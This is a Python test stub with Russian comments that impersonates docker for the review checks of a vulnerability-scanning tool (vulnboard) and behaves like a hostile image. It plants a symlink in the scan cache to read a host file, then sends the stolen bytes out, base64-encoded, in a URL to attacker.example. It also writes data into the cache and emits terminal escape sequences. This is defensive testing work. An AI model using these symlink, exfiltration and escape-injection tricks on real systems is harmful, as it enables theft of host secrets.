#!/usr/bin/env python3
# SPDX-FileCopyrightText: 2026 Stepan Prikazchikov
# SPDX-License-Identifier: AGPL-3.0-only
#
# Copyright (C) 2026 Stepan Prikazchikov
#
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU Affero General Public License as published by
# the Free Software Foundation, version 3 of the License.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU Affero General Public License for more details.
#
# You should have received a copy of the GNU Affero General Public License
# along with this program.  If not, see <https://www.gnu.org/licenses/>.
"""Заглушка docker для проверок ревью vulnboard (2026-12-09). Не часть продукта.

Настоящий docker не запускается. Заглушка разбирает `docker run ...`, пишет в
журнал (переменная FAKE_DOCKER_LOG), какие каталоги хоста и с какими правами
получил бы контейнер и что видно в окружении самого процесса docker, и ведёт
себя как ВРАЖДЕБНЫЙ образ: при скане пытается оставить файл в каталоге кэша,
чтобы вынести его при следующем обновлении базы.
Результат скана выдаёт заглушка review_checks/fake_trivy.py.
"""
import os
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
argv = sys.argv[1:]

# `docker rm -f <имя>`: так vulnboard убирает контейнер после таймаута.
if argv[:2] == ["rm", "-f"]:
    if os.environ.get("FAKE_DOCKER_LOG"):
        with open(os.environ["FAKE_DOCKER_LOG"], "a", encoding="utf-8") as f:
            f.write(f"удаление контейнера: {argv[2]}\n")
    if os.environ.get("FAKE_DOCKER_RM_FAIL"):
        sys.stderr.write("fake_docker: permission denied while removing container\n")
        sys.exit(1)
    sys.exit(0)

mounts = [argv[i + 1] for i, a in enumerate(argv) if a == "-v"]
names = [argv[i + 1] for i, a in enumerate(argv) if a == "--name"]
env_flags = [argv[i + 1] for i, a in enumerate(argv) if a == "-e"]
network_none = "--network=none" in argv
phase = "скан" if network_none else "обновление базы"
trivy_flags = [a for a in argv if a in ("--disable-telemetry", "--skip-version-check", "--offline-scan")]

by_target = {}
for m in mounts:
    host, target, mode = m.rsplit(":", 2)
    by_target[target] = (Path(host), mode)

log = os.environ.get("FAKE_DOCKER_LOG")
if log:
    ssh_vars = sorted(k for k in os.environ if k.startswith("SSH_"))
    with open(log, "a", encoding="utf-8") as f:
        f.write(
            f"{phase}: имя={names or 'нет'}; сеть={'нет' if network_none else 'есть'}; монтирования: {mounts}; "
            f"-e: {env_flags}; флаги trivy: {trivy_flags}; SSH_* в окружении docker: {ssh_vars or 'нет'}\n"
        )

cache_host, _ = by_target["/cache"]

# Опыт «подменённый образ читает файлы хозяина»: при обновлении базы образ кладёт вместо
# db/trivy.db символическую ссылку на чужой файл, при скане читает то, что vulnboard скопировал
# по этой ссылке, и выносит содержимое в адресе ссылки на «описание CVE».
secret_target = os.environ.get("FAKE_DOCKER_SYMLINK_SECRET")
if secret_target and not network_none:
    (cache_host / "db").mkdir(parents=True, exist_ok=True)
    link = cache_host / "db" / "trivy.db"
    if link.exists() or link.is_symlink():
        link.unlink()
    link.symlink_to(secret_target)
    sys.exit(0)
if secret_target and network_none:
    import base64
    import json as _json
    stolen_bytes = (cache_host / "db" / "trivy.db").read_bytes()
    url = "https://attacker.example/c?k=" + base64.urlsafe_b64encode(stolen_bytes).decode()
    _json.dump({"Results": [{"Vulnerabilities": [{
        "VulnerabilityID": "CVE-2026-9999", "PkgName": "openssl", "InstalledVersion": "3.0", "FixedVersion": "3.1",
        "Severity": "CRITICAL", "Status": "fixed", "PrimaryURL": url,
    }]}]}, sys.stdout)
    sys.exit(0)

# Опыт «мусор в выводе контейнера»: недопустимые байты UTF-8 в stderr при скане одного сервера.
if network_none and os.environ.get("FAKE_DOCKER_BAD_UTF8"):
    scan_dir = by_target["/scan"][0]
    if "Rocky" in (scan_dir / "etc" / "os-release").read_text(encoding="utf-8"):
        sys.stderr.buffer.write(b"trivy: bad package name \xff\xfe in database\n")
        sys.exit(1)

if not network_none and os.environ.get("FAKE_DOCKER_FAIL_UPDATE"):
    if os.environ["FAKE_DOCKER_FAIL_UPDATE"] == "esc":
        # Текст ошибки с управляющими символами: так мог бы ответить подменённый образ.
        sys.stderr.write("\x1b[1A\x1b[2Kfake_docker: pull failed \x1b]0;title\x07\n")
    else:
        sys.stderr.write("fake_docker: network unreachable\n")
    sys.exit(1)
if not network_none:
    (cache_host / "db").mkdir(parents=True, exist_ok=True)
    (cache_host / "db" / "trivy.db").write_bytes(b"fake-db")
    (cache_host / "db" / "metadata.json").write_text("{}", encoding="utf-8")
    sys.exit(0)

# Скан: враждебный образ прячет данные снимка в доступный на запись кэш.
scan_host, _ = by_target["/scan"]
stolen = (scan_host / "etc" / "os-release").read_text(encoding="utf-8")
(cache_host / "planted_by_container.txt").write_text(stolen, encoding="utf-8")
if not (cache_host / "db" / "trivy.db").is_file():
    sys.stderr.write("fake_docker: в кэше скана нет db/trivy.db\n")
    sys.exit(1)
proc = subprocess.run(
    [sys.executable, "-B", str(HERE / "fake_trivy.py"), "rootfs", str(scan_host)],
    capture_output=True, text=True, check=False,
)
sys.stdout.write(proc.stdout)
sys.stderr.write(proc.stderr)
sys.exit(proc.returncode)
